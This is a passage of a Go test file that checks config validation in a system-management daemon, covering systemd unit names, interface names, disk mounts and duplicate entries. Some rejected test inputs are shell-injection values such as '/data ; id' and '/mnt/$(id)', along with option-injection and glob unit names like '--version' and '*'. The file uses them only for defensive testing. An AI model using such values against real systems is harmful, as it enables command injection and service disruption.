		{"0s", false}, // zero stays legal
		{"-5s", true},
		{"-1h30m", true},
		{"-0.5s", true},
		{"soon", true}, // not a duration at all
	} {
		err := p.ValidateVars("svc", true, map[string]any{"every": tc.val})
		switch {
		case tc.wantErr && err == nil:
			t.Errorf("duration %q was accepted, want rejected", tc.val)
		case !tc.wantErr && err != nil:
			t.Errorf("duration %q was rejected: %v", tc.val, err)
		}
	}
}

// TestMonitorIntervalFloor covers the params side, which is a different rule
// from the duration var: these intervals drive a sampler loop and a systemctl
// poll, so anything under a second is refused outright rather than merely
// required to be positive.
func TestMonitorIntervalFloor(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	for _, field := range []string{"cpu_sample_interval", "service_check_interval"} {
		re := regexp.MustCompile(`(?m)^` + field + `[ \t]*=.*$`)
		for _, tc := range []struct {
			val     string
			wantErr bool
		}{
			{"1s", false},  // exactly the floor
			{"30s", false}, // slower is always fine
			{"999ms", true},
			{"0s", true},
			{"-1s", true},
		} {
			line := []byte(field + ` = "` + tc.val + `"`)
			raw := re.ReplaceAllLiteral(base, line)
			if !bytes.Contains(raw, line) {
				t.Fatalf("could not rewrite %s for %q", field, tc.val)
			}
			dir := t.TempDir()
			path := filepath.Join(dir, "systemcore.toml")
			if err := os.WriteFile(path, raw, 0o644); err != nil {
				t.Fatal(err)
			}
			_, err := config.New(path, filepath.Join(dir, "setting.toml"))
			switch {
			case tc.wantErr && err == nil:
				t.Errorf("%s = %q was accepted, want rejected", field, tc.val)
			case tc.wantErr && !strings.Contains(err.Error(), "monitor."+field):
				t.Errorf("%s = %q was rejected by something else: %v", field, tc.val, err)
			case !tc.wantErr && err != nil:
				t.Errorf("%s = %q was rejected: %v", field, tc.val, err)
			}
		}
	}
}

// TestUndeclaredNamesAreRejected pins the rule that makes the params file the
// single source of structure: every name the settable file uses must have been
// declared in the read-only one.
//
// It matters most for the two blocks an operator is most likely to hand-edit.
// A [service.test] with no [service.test] declaration has no unit to act on and
// no template to render, and a [firewall.input.test] with no declaration has no
// protocol or port — both would otherwise be silently ignored, leaving someone
// staring at a service that never starts or a port that never opens with
// nothing in the log to explain it.
//
// The same check has to hold on all three ways a setting reaches the daemon,
// which is why each surface is exercised rather than just the loader: the seed
// in [default_setting] (checked when params load, so a bad seed cannot be
// written out on first boot), the setting file at startup, and an imported
// payload.
func TestUndeclaredNamesAreRejected(t *testing.T) {
	cases := []struct {
		name  string
		block string
		want  string
	}{
		{
			"service", "[service.test]\nenabled = true\n",
			"service.test is not declared",
		},
		{
			"firewall input", "[firewall.input.test]\nenabled = true\nsources = []\n",
			"firewall.input.test is not declared",
		},
		{
			// Any NIC may be named by its device, except one that has an
			// alternative name: eth0 is mgmt's.
			"interface", "[network.interface.eth0]\nips = [\"10.0.0.1/24\"]\n",
			"network.interface.eth0: there is no interface by that name",
		},
		{
			// ssh declares no vars at all, so any key here is undeclared.
			"service var", "[service.ssh.vars]\nbogus = 1\n",
			"service.ssh.vars.bogus is not declared",
		},
	}

	// Seeded into [default_setting], the block has to fail at params load —
	// before seedFromDefault ever writes it to disk.
	t.Run("default_setting", func(t *testing.T) {
		_, paramsPath, _ := newStore(t)
		base, err := os.ReadFile(paramsPath)
		if err != nil {
			t.Fatal(err)
		}
		for _, tc := range cases {
			dir := t.TempDir()
			path := filepath.Join(dir, "systemcore.toml")
			raw := append(append([]byte(nil), base...), []byte("\n"+prefixTables(tc.block, "default_setting."))...)
			if err := os.WriteFile(path, raw, 0o644); err != nil {
				t.Fatal(err)
			}
			_, err := config.New(path, filepath.Join(dir, "setting.toml"))
			assertRejected(t, "default_setting "+tc.name, err, tc.want)
		}
	})

	// The same block in the setting file has to fail at startup, and again when
	// it arrives as an import payload.
	t.Run("setting file and import", func(t *testing.T) {
		store, paramsPath, _ := newStore(t)
		base, err := store.Export()
		if err != nil {
			t.Fatal(err)
		}
		for _, tc := range cases {
			raw := append(append([]byte(nil), base...), []byte("\n"+tc.block)...)

			if err := store.Validate(raw); err == nil {
				t.Errorf("import %s: was accepted, want rejected", tc.name)
			} else {
				assertRejected(t, "import "+tc.name, err, tc.want)
			}

			settingPath := filepath.Join(t.TempDir(), "setting.toml")
			if err := os.WriteFile(settingPath, raw, 0o644); err != nil {
				t.Fatal(err)
			}
			_, err := config.New(paramsPath, settingPath)
			assertRejected(t, "load "+tc.name, err, tc.want)
		}
	})
}

// prefixTables rewrites "[service.test]" into "[default_setting.service.test]"
// so one block can be tested on both the params and the setting side.
func prefixTables(block, prefix string) string {
	return tableHeaderRE.ReplaceAllString(block, "["+prefix+"$1]")
}

var tableHeaderRE = regexp.MustCompile(`(?m)^\[([^\[\]]+)\]$`)

func assertRejected(t *testing.T, what string, err error, want string) {
	t.Helper()
	switch {
	case err == nil:
		t.Errorf("%s: was accepted, want rejected", what)
	case !strings.Contains(err.Error(), want):
		t.Errorf("%s: rejected by something else\n got: %v\nwant: %s", what, err, want)
	}
}

// TestFirewallServiceNeedsNoDeclaration guards the one deliberate exception to
// the rule above. The firewall carries an enabled flag like a service but has
// no systemd unit, so it is never declared in [service.*] — and must still be
// accepted under that name.
func TestFirewallServiceNeedsNoDeclaration(t *testing.T) {
	store, _, _ := newStore(t)
	base, err := store.Export()
	if err != nil {
		t.Fatal(err)
	}

	ok := append(append([]byte(nil), base...), []byte("\n[service.firewall]\nenabled = true\n")...)
	if err := store.Validate(ok); err != nil {
		t.Errorf("[service.firewall] was rejected: %v", err)
	}

	// It takes no vars, though: there is no template to render them into.
	withVars := append(append([]byte(nil), base...),
		[]byte("\n[service.firewall]\nenabled = true\n[service.firewall.vars]\nx = 1\n")...)
	if err := store.Validate(withVars); err == nil {
		t.Error("[service.firewall.vars] was accepted, want rejected")
	}
}

// TestDomainVarMatchesDNSSearch pins that "a domain name" means one thing in
// this package: the domain and host var types reject what dns.search rejects —
// "a..b", a trailing '-', a 64-character label — rather than accept an NTP
// server name that would only show up as a lookup that never resolves.
func TestDomainVarMatchesDNSSearch(t *testing.T) {
	store, _, _ := newStore(t)
	p := store.Params()

	// ntp's server1 is declared type = "host", the union that includes domain.
	for _, tc := range []struct {
		val      string
		accepted bool
	}{
		{"pool.ntp.org", true},
		{"a-b.example.com", true},
		{"192.168.1.1", true}, // the ip half of the union
		{"2001:db8::1", true},
		{strings.Repeat("a", 63) + ".example.com", true},

		{"a..b", false},                                   // empty label
		{"bad-.example.com", false},                       // trailing '-'
		{"-bad.example.com", false},                       // leading '-'
		{".example.com", false},                           // leading dot
		{"example.com.", false},                           // trailing dot
		{strings.Repeat("a", 64) + ".example.com", false}, // label over 63
		{"not a host!", false},
	} {
		hostErr := p.ValidateVars("ntp", true, map[string]any{"server1": tc.val})
		if (hostErr == nil) != tc.accepted {
			t.Errorf("host var %q: accepted = %v, want %v (%v)", tc.val, hostErr == nil, tc.accepted, hostErr)
		}

		// An address is only legal for host, not for a bare domain, so the two
		// are compared on names alone.
		if _, aerr := netip.ParseAddr(tc.val); aerr == nil {
			continue
		}
		searchErr := store.Validate(settingWithSearch(t, store, tc.val))
		if (searchErr == nil) != (hostErr == nil) {
			t.Errorf("%q: dns.search and the host var disagree\n search: %v\n   host: %v",
				tc.val, searchErr, hostErr)
		}
	}
}

// settingWithSearch returns the current setting with one dns.search entry.
func settingWithSearch(t *testing.T, store *config.Store, domain string) []byte {
	t.Helper()
	raw, err := store.Export()
	if err != nil {
		t.Fatal(err)
	}
	line := []byte("search = ['" + domain + "']")
	out := searchLineRE.ReplaceAllLiteral(raw, line)
	if !bytes.Contains(out, line) {
		t.Fatalf("could not rewrite the search line for %q", domain)
	}
	return out
}

// TestUnitNameIsValidated covers the rules on a systemd unit name.
//
// The name is passed to exec.Command as one argument after the verb, so there
// is no shell to inject into — but systemctl and systemd do two things with an
// argument in that position that a shell is not needed for. systemctl parses
// options wherever they appear ("systemctl is-active --version" prints a
// version), and systemd expands globs itself against the loaded units
// ("systemctl stop '*'" stops everything). The suffix rule closes a third gap:
// "reboot.target" is an addressable unit name, so without it the service
// enable/disable path doubles as a reboot button.
func TestUnitNameIsValidated(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	for _, tc := range []struct {
		unit string
		want string // "" means it should load
	}{
		{"ssh.service", ""},
		{"snmpd.socket", ""},
		{"backup.timer", ""},
		{"getty@tty1.service", ""}, // instantiated template
		{"dev-disk-by\\x2did.service", "must be letters"},
		{"my_svc-2.0:x.service", ""}, // the rest of systemd's character set

		{"--version", "must not begin with '-'"},
		{"-H", "must not begin with '-'"},
		{"*", "must be letters"},
		{"ssh*.service", "must be letters"},
		{"ssh?.service", "must be letters"},
		{"ssh .service", "must be letters"},
		{"ssh\n.service", "must be letters"},
		{"/etc/systemd/system/ssh.service", "must be letters"},

		{"reboot.target", "must end in"},
		{"poweroff.target", "must end in"},
		{"emergency.target", "must end in"},
		{"data.mount", "must end in"},
		{"ssh", "must end in"}, // systemctl would default it to ssh.service
		{".service", "bare suffix"},

		{"a@b@c.service", "at most one"},
		{"getty@.service", "names a template but no instance"},
		{"@tty1.service", "nothing before its '@'"},

		{strings.Repeat("a", 247) + ".service", ""}, // exactly 255
		{strings.Repeat("a", 248) + ".service", "longer than the 255"},
	} {
		raw := replaceUnitLine(t, base, "ssh.service", tc.unit)
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("unit = %q was rejected: %v", tc.unit, err)
		case tc.want != "" && err == nil:
			t.Errorf("unit = %q was accepted, want rejected", tc.unit)
		case tc.want != "" && !strings.Contains(err.Error(), tc.want):
			t.Errorf("unit = %q\n got: %v\nwant it to contain: %s", tc.unit, err, tc.want)
		}
	}
}

// TestResetStopServicesAreUnitNames pins that reset actions get the same rules.
// They name units in the same exec-argument position, so "*" there would stop
// every loaded unit before the wipe.
func TestResetStopServicesAreUnitNames(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	for _, tc := range []struct {
		list string
		want string
	}{
		{`["test.service"]`, ""},
		{`["a.service", "b.socket"]`, ""},
		{`["*"]`, "must be letters"},
		{`["ssh*.service"]`, "must be letters"},
		{`["--version"]`, "must not begin with '-'"},
		{`["reboot.target"]`, "must end in"},
		{`[""]`, "is empty"},
	} {
		line := []byte("stop_services = " + tc.list)
		raw := stopServicesLineRE.ReplaceAllLiteral(base, line)
		if !bytes.Contains(raw, line) {
			t.Fatalf("could not rewrite stop_services for %s", tc.list)
		}
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("stop_services = %s was rejected: %v", tc.list, err)
		case tc.want != "" && err == nil:
			t.Errorf("stop_services = %s was accepted, want rejected", tc.list)
		case tc.want != "" && !strings.Contains(err.Error(), tc.want):
			t.Errorf("stop_services = %s\n got: %v\nwant it to contain: %s", tc.list, err, tc.want)
		}
	}
}

// TestDuplicateUnitIsRejected: two services owning one unit would fight, since
// enabling the first and disabling the second leaves the unit in whichever
// state the reconcile engine converged last.
func TestDuplicateUnitIsRejected(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	// snmpd.service is already declared by service.snmp.
	raw := replaceUnitLine(t, base, "systemd-timesyncd.service", "snmpd.service")
	dir := t.TempDir()
	path := filepath.Join(dir, "systemcore.toml")
	if err := os.WriteFile(path, raw, 0o644); err != nil {
		t.Fatal(err)
	}
	_, err = config.New(path, filepath.Join(dir, "setting.toml"))
	if err == nil {
		t.Fatal("two services sharing one unit was accepted, want rejected")
	}
	// Validation walks the services alphabetically, so neither name is "the
	// second one"; the message has to be usable from either end and name both.
	for _, want := range []string{"snmpd.service", "service.snmp", "service.ntp"} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("error does not mention %s: %v", want, err)
		}
	}
}

// replaceUnitLine rewrites the one `unit = "<old>"` line in the params file.
func replaceUnitLine(t *testing.T, base []byte, old, unit string) []byte {
	t.Helper()
	re := regexp.MustCompile(`(?m)^unit[ \t]*=[ \t]*"` + regexp.QuoteMeta(old) + `"[ \t]*$`)
	// strconv.Quote produces a TOML basic string, so a backslash or a newline
	// in the test case survives decoding as itself. A literal string could not
	// carry the newline at all.
	line := []byte("unit = " + strconv.Quote(unit))
	out := re.ReplaceAllLiteral(base, line)
	if !bytes.Contains(out, line) {
		t.Fatalf("could not rewrite the %q unit line", old)
	}
	return out
}

var stopServicesLineRE = regexp.MustCompile(`(?m)^stop_services[ \t]*=.*$`)

// TestToolPathsMustBeAbsolute covers the absolute-path rule on the values that
// name a binary to exec or a file outside the project.
//
// The bare-name case is the one that motivates the rule: exec.Command resolves
// a name with no separator through LookPath, so "systemctl" runs whatever the
// daemon's inherited PATH points at rather than what the file says. A relative
// path is the same problem against the working directory. Neither is caught by
// the canonical-form rule, because both are already in canonical form.
func TestToolPathsMustBeAbsolute(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	for _, field := range []struct {
		name string
		re   *regexp.Regexp
		good string
	}{
		{"paths.systemctl", systemctlLineRE, "/bin/systemctl"},
		{"firewall.iptables", iptablesLineRE, "/usr/sbin/iptables"},
	} {
		for _, tc := range []struct {
			val      string
			accepted bool
		}{
			{field.good, true},
			{"systemctl", false},           // resolved through $PATH
			{"bin/systemctl", false},       // resolved against the working directory
			{"../../bin/systemctl", false}, // canonical, and still relative
		} {
			line := []byte(strings.SplitN(field.name, ".", 2)[1] + ` = "` + tc.val + `"`)
			raw := field.re.ReplaceAllLiteral(base, line)
			if !bytes.Contains(raw, line) {
				t.Fatalf("could not rewrite %s for %q", field.name, tc.val)
			}
			dir := t.TempDir()
			path := filepath.Join(dir, "systemcore.toml")
			if err := os.WriteFile(path, raw, 0o644); err != nil {
				t.Fatal(err)
			}
			_, err := config.New(path, filepath.Join(dir, "setting.toml"))
			switch {
			case tc.accepted && err != nil:
				t.Errorf("%s = %q was rejected: %v", field.name, tc.val, err)
			case !tc.accepted && err == nil:
				t.Errorf("%s = %q was accepted, want rejected", field.name, tc.val)
			case !tc.accepted && !strings.Contains(err.Error(), "must be an absolute path"):
				t.Errorf("%s = %q was rejected by something else: %v", field.name, tc.val, err)
			}
		}
	}
}

// TestTemplateAndConfigAreTreatedDifferently pins the asymmetry between the two
// paths that sit side by side in one service block.
//
// template is checked on disk — it must exist and be a regular file — because
// it ships inside the project rather than describing the host, so a missing one
// is a broken installation. Lstat means a symlink is refused rather than
// followed, since the renderer copies the template's content into the service's
// config file.
//
// config gets the opposite treatment: value-shape rules (absolute, canonical,
// no shell characters) and no stat at all, because it is the file systemCore
// generates and on a fresh box it is legitimately absent.
func TestTemplateAndConfigAreTreatedDifferently(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	// Fixtures for the file types a template must not be.
	fix := t.TempDir()
	if err := os.Mkdir(filepath.Join(fix, "adir"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(fix, "real.conf"), []byte("x"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/etc/hostname", filepath.Join(fix, "link.conf")); err != nil {
		t.Fatal(err)
	}

	load := func(t *testing.T, re *regexp.Regexp, line string) error {
		t.Helper()
		raw := re.ReplaceAllLiteral(base, []byte(line))
		if !bytes.Contains(raw, []byte(line)) {
			t.Fatalf("could not rewrite %q", line)
		}
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		return err
	}

	for _, tc := range []struct {
		template string
		want     string // "" means it should load
	}{
		{"./template/snmpd.conf", ""}, // the shipped value, relative to the working directory
		{"template/snmpd.conf", ""},   // no leading ./
		{fix + "/real.conf", ""},      // absolute is allowed too

		{"./template/does-not-exist.conf", "no such file or directory"},
		{fix + "/adir", "is not a regular file"},
		{fix + "/link.conf", "is not a regular file"}, // Lstat does not follow it
		{"/dev/null", "is not a regular file"},
	} {
		err := load(t, snmpTemplateLineRE, `template = "`+tc.template+`"`)
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("template = %q was rejected: %v", tc.template, err)
		case tc.want != "" && err == nil:
			t.Errorf("template = %q was accepted, want rejected", tc.template)
		case tc.want != "" && !strings.Contains(err.Error(), tc.want):
			t.Errorf("template = %q\n got: %v\nwant it to contain: %s", tc.template, err, tc.want)
		}
	}

	// config: not stat'd, so a path that does not exist yet is fine and a
	// directory is not its problem — but the string rules still apply.
	for _, tc := range []struct {
		config string
		want   string
	}{
		{"/etc/snmp/snmpd.conf", ""},
		{"/nonexistent/dir/out.conf", ""}, // generated later, absence is normal
		{fix + "/adir", ""},               // deliberately not checked
		{"etc/snmp/snmpd.conf", "must be an absolute path"},
		{"/etc/snmp/../snmp/snmpd.conf", "not in canonical form"},
	} {
		err := load(t, snmpConfigLineRE, `config = "`+tc.config+`"`)
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("config = %q was rejected: %v", tc.config, err)
		case tc.want != "" && err == nil:
			t.Errorf("config = %q was accepted, want rejected", tc.config)
		case tc.want != "" && !strings.Contains(err.Error(), tc.want):
			t.Errorf("config = %q\n got: %v\nwant it to contain: %s", tc.config, err, tc.want)
		}
	}
}

var snmpTemplateLineRE = regexp.MustCompile(`(?m)^template[ \t]*=[ \t]*"\./template/snmpd\.conf"[ \t]*$`)

// TestDeviceNameIsValidated covers the interface-name rules.
//
// They are narrower than the kernel's on purpose. dev_valid_name() in
// net/core/dev.c rejects only '/', ':', whitespace, "." and ".." and an
// over-long name — "a;b" and "a|b" really do create a link — but no naming
// scheme in use produces those, and an allowlist is the only form of the rule
// that also covers '%' (the kernel's auto-numbering specifier) and non-ASCII.
//
// Nothing here is about injection: the name goes to netlink, not to exec. What
// it buys is a clear error at load instead of a "link not found" at reconcile,
// long after startup reported success.
func TestDeviceNameIsValidated(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	cases := []struct {
		device string
		want   string // "" means it should load
	}{
		{"eth0", ""},
		{"enp6s18", ""},    // systemd predictable name
		{"br-lan", ""},     // bridge
		{"bond0", ""},      // bond
		{"eth0.100", ""},   // VLAN sub-interface
		{"veth1a2b3c", ""}, // container veth
		{"my_nic", ""},
		{strings.Repeat("a", 15), ""}, // IFNAMSIZ - 1, the longest the kernel takes

		{strings.Repeat("a", 16), "longer than the 15"},
		{"eth0:1", "must be letters"}, // an address label, never a link
		{"eth/0", "must be letters"},
		{"eth 0", "must be letters"},
		{"eth\t0", "must be letters"},
		{"eth\n0", "must be letters"},
		{"eth%d", "must be letters"}, // the kernel's auto-numbering specifier
		{"eth０", "must be letters"},  // fullwidth digit: valid to the kernel

		{"0eth", "must start with a letter"},
		{"5g", "must start with a letter"},
		{"-eth0", "must start with a letter"},
		{"_eth0", "must start with a letter"},
		{".", "must start with a letter"},
		{"..", "must start with a letter"},
	}

	// Every character the kernel accepts but no naming scheme produces. The
	// kernel really does create links called "a;b" and "a|b"; only '%' is
	// refused, and only because it is the auto-numbering specifier.
	for _, c := range "!\"#$%&'()*+,;<=>?@[\\]^`{|}~" {
		cases = append(cases, struct {
			device string
			want   string
		}{"a" + string(c) + "b", "must be letters"})
	}

	for _, tc := range cases {
		line := []byte("device = " + strconv.Quote(tc.device))
		raw := deviceLineRE.ReplaceAllLiteral(base, line)
		if !bytes.Contains(raw, line) {
			t.Fatalf("could not rewrite the device line for %q", tc.device)
		}
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("device = %q was rejected: %v", tc.device, err)
		case tc.want != "" && err == nil:
			t.Errorf("device = %q was accepted, want rejected", tc.device)
		case tc.want != "" && !strings.Contains(err.Error(), tc.want):
			t.Errorf("device = %q\n got: %v\nwant it to contain: %s", tc.device, err, tc.want)
		}
	}
}

// TestDuplicateDeviceIsRejected pins the rule that keeps the control flag
// meaningful. control = false on the management alias is what stops gRPC from
// changing the NIC the caller is talking over; a second alias naming the same
// device with control = true would reach it anyway.
func TestDuplicateDeviceIsRejected(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	// A second name for the same NIC as [network.physical.mgmt]. The rule does
	// not look at the control flags — even matching ones would fight — but the
	// case it exists for is this alias carrying control = true while mgmt
	// withholds it.
	raw := append(append([]byte(nil), base...),
		[]byte("\n[network.physical.wan]\ndevice = \"eth0\"\ncontrol = true\n")...)

	dir := t.TempDir()
	path := filepath.Join(dir, "systemcore.toml")
	if err := os.WriteFile(path, raw, 0o644); err != nil {
		t.Fatal(err)
	}
	_, err = config.New(path, filepath.Join(dir, "setting.toml"))
	if err == nil {
		t.Fatal("two aliases on one device was accepted, want rejected")
	}
	// Iteration is alphabetical, so the message has to name both aliases to be
	// usable from either end.
	for _, want := range []string{"eth0", "network.physical.mgmt", "network.physical.wan"} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("error does not mention %s: %v", want, err)
		}
	}
}

var deviceLineRE = regexp.MustCompile(`(?m)^device[ \t]*=.*$`)

// TestDisksAreValidated covers [monitor.disk.<alias>].
//
// Nothing here reaches exec — each mount goes to statfs — so the failures these
// rules catch are quiet ones. A relative path succeeds against whatever the
// daemon's working directory resolves to, and "//" or "/." name a filesystem
// that is already reported under another spelling. Neither produces an error at
// runtime; they produce a wrong or duplicated row in the push.
//
// The aliases with a dot, a space or CJK are written as quoted keys, which is
// the only way TOML lets them through to the validator at all.
func TestDisksAreValidated(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}
	alias32 := strings.Repeat("a", 32)

	for _, tc := range []struct {
		tables string
		want   string // "" means it should load
	}{
		{disk("system", "/"), ""},
		{disk("system", "/") + disk("data", "/data") + disk("log-1_x", "/var/log"), ""},
		{disk(alias32, "/"), ""},

		{disk(`"a.b"`, "/"), "monitor.disk.a.b: alias"},
		{disk(`"a b"`, "/"), "monitor.disk.a b: alias"},
		{disk(`"磁碟"`, "/"), "monitor.disk.磁碟: alias"},
		{disk(alias32+"a", "/"), "monitor.disk." + alias32 + "a: alias"},

		{disk("data", ""), "monitor.disk.data.mount is required"},
		{"[monitor.disk.data]\n\n", "monitor.disk.data.mount is required"},
		{disk("data", "data"), `monitor.disk.data.mount "data" must be an absolute path`},
		{disk("data", "../.."), `monitor.disk.data.mount "../.." must be an absolute path`},
		{disk("data", "//"), `monitor.disk.data.mount "//" is not in canonical form`},
		{disk("data", "/."), `monitor.disk.data.mount "/." is not in canonical form`},
		{disk("data", "/data/"), `monitor.disk.data.mount "/data/" is not in canonical form`},
		{disk("data", "/data ; id"), `monitor.disk.data.mount "/data ; id" must not contain ";"`},
		{disk("data", "/mnt/$(id)"), `monitor.disk.data.mount "/mnt/$(id)" must not contain "$"`},
		{disk("data", `/mnt/a\nb`), "monitor.disk.data.mount"},

		// Reported against the alias declared second.
		{disk("system", "/") + disk("output", "/"),
			`monitor.disk.output.mount "/" is already used by monitor.disk.system`},
	} {
		raw := withDisks(t, base, tc.tables)
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("%s was rejected: %v", tc.tables, err)
		case tc.want != "" && err == nil:
			t.Errorf("%s was accepted, want rejected", tc.tables)
		case tc.want != "" && !strings.Contains(err.Error(), tc.want):
			t.Errorf("%s\n got: %v\nwant it to contain: %s", tc.tables, err, tc.want)
		}
	}
}

// TestParamsListsRejectDuplicates covers the two lists in the read-only file. A
// list that says something twice is a question for the operator rather than a
// decision this package makes on their behalf. (Disk mounts are tables, not a
// list; their repeat rule is in TestDisksAreValidated.)
func TestParamsListsRejectDuplicates(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	for _, tc := range []struct {
		name string
		re   *regexp.Regexp
		line string
		want string
	}{
		{
			"stop_services", stopServicesLineRE,
			`stop_services = ["a.service", "b.service", "a.service"]`,
			`reset.factory.stop_services[2] "a.service" is already listed at [0]`,
		},
		{
			"targets", targetsLineRE,
			`targets = ["/data", "/data/cache", "/data"]`,
			`reset.factory.targets[2] "/data" is already listed at [0]`,
		},
	} {
		raw := tc.re.ReplaceAllLiteral(base, []byte(tc.line))
		if !bytes.Contains(raw, []byte(tc.line)) {
			t.Fatalf("could not rewrite %s", tc.name)
		}
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		if err == nil {
			t.Errorf("%s: a repeated entry was accepted, want rejected", tc.name)
			continue
		}
		if !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s\n got: %v\nwant it to contain: %s", tc.name, err, tc.want)
		}
	}
}

// TestSettingListsRejectDuplicates covers the four lists in the settable file.
//
// The IP-bearing lists are compared as parsed values, not as text, so the two
// ways of writing one IPv6 prefix count as the repeat they are. Routes have no
// name — the three fields are the identity — so their check compares all three.
func TestSettingListsRejectDuplicates(t *testing.T) {
	store, _, _ := newStore(t)
	base, err := store.Export()
	if err != nil {
		t.Fatal(err)
	}

	for _, tc := range []struct {
		name string
		re   *regexp.Regexp
		line string
		want string
	}{
		{
			"ips, literal repeat", settingIPsLineRE,
			`ips = ['192.168.1.150/24', '10.0.0.1/24', '192.168.1.150/24']`,
			`network.interface.mgmt.ips[2] "192.168.1.150/24" is the same prefix as [0]`,
		},
		{
			// Same prefix, different spelling: uppercase hex and an expanded
			// zero group. A string comparison would miss this one.
			"ips, same v6 prefix spelled differently", settingIPsLineRE,
			`ips = ['2001:db8::1/64', '2001:0DB8:0000::1/64']`,
			`network.interface.mgmt.ips[1] "2001:0DB8:0000::1/64" is the same prefix as [0]`,
		},
		{
			"sources", settingSourcesLineRE,
			`sources = ['10.0.0.0/8', '0.0.0.0/0', '10.0.0.0/8']`,
			`.sources[2] "10.0.0.0/8" is the same prefix as [0]`,
		},
		{
			"nameservers", settingNameserversLineRE,
			`nameservers = ['8.8.8.8', '1.1.1.1', '8.8.8.8']`,
			`dns.nameservers[2] "8.8.8.8" is the same address as [0]`,
		},
		{
			"search", searchLineRE,
			`search = ['corp.example', 'lab.example', 'corp.example']`,
			`dns.search[2] "corp.example" is the same domain as [0]`,
		},
		{
			// DNS names are case-insensitive, so these are one search domain.
			"search, different case", searchLineRE,
			`search = ['corp.example', 'CORP.Example']`,
			`dns.search[1] "CORP.Example" is the same domain as [0] "corp.example"`,
		},
	} {
		raw := tc.re.ReplaceAllLiteral(base, []byte(tc.line))
		if !bytes.Contains(raw, []byte(tc.line)) {
			t.Fatalf("could not rewrite %s", tc.name)
		}
		err := store.Validate(raw)
		if err == nil {
			t.Errorf("%s: a repeated entry was accepted, want rejected", tc.name)
			continue
		}
		if !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s\n got: %v\nwant it to contain: %s", tc.name, err, tc.want)
		}
	}

	// A route repeats only when all three fields match, so the near misses have
	// to be accepted for the check to mean anything.
	const dupRoute = "\n[[route]]\ndestination = '0.0.0.0/0'\ngateway = '192.168.1.1'\ninterface = 'mgmt'\n"
	if err := store.Validate(append(append([]byte(nil), base...), []byte(dupRoute)...)); err == nil {
		t.Error("a repeated route was accepted, want rejected")
	} else if want := "route[1] (0.0.0.0/0 via 192.168.1.1 on mgmt) is the same route as route[0]"; !strings.Contains(err.Error(), want) {
		t.Errorf("route\n got: %v\nwant it to contain: %s", err, want)
	}

	// Another gateway to the same destination is a near miss too, but one
	// that also needs metrics; TestRouteMetrics covers it.
	for _, near := range []string{
		"\n[[route]]\ndestination = '10.0.0.0/8'\ngateway = '192.168.1.1'\ninterface = 'mgmt'\n",
	} {
		if err := store.Validate(append(append([]byte(nil), base...), []byte(near)...)); err != nil {
			t.Errorf("a route differing in one field was rejected: %v", err)
		}
	}
}

var (
	settingIPsLineRE         = regexp.MustCompile(`(?m)^ips[ \t]*=.*$`)
	settingSourcesLineRE     = regexp.MustCompile(`(?m)^sources[ \t]*=.*$`)
	settingNameserversLineRE = regexp.MustCompile(`(?m)^nameservers[ \t]*=.*$`)
)

// TestDisksMayBeEmpty: no [monitor.disk.*] at all means this box reports no
// disk usage, the same way empty ip6tables paths mean IPv6 is not managed —
// and "accepted" has to mean no disks, not a default quietly filled in.
func TestDisksMayBeEmpty(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}
	raw := withDisks(t, base, "")
	dir := t.TempDir()
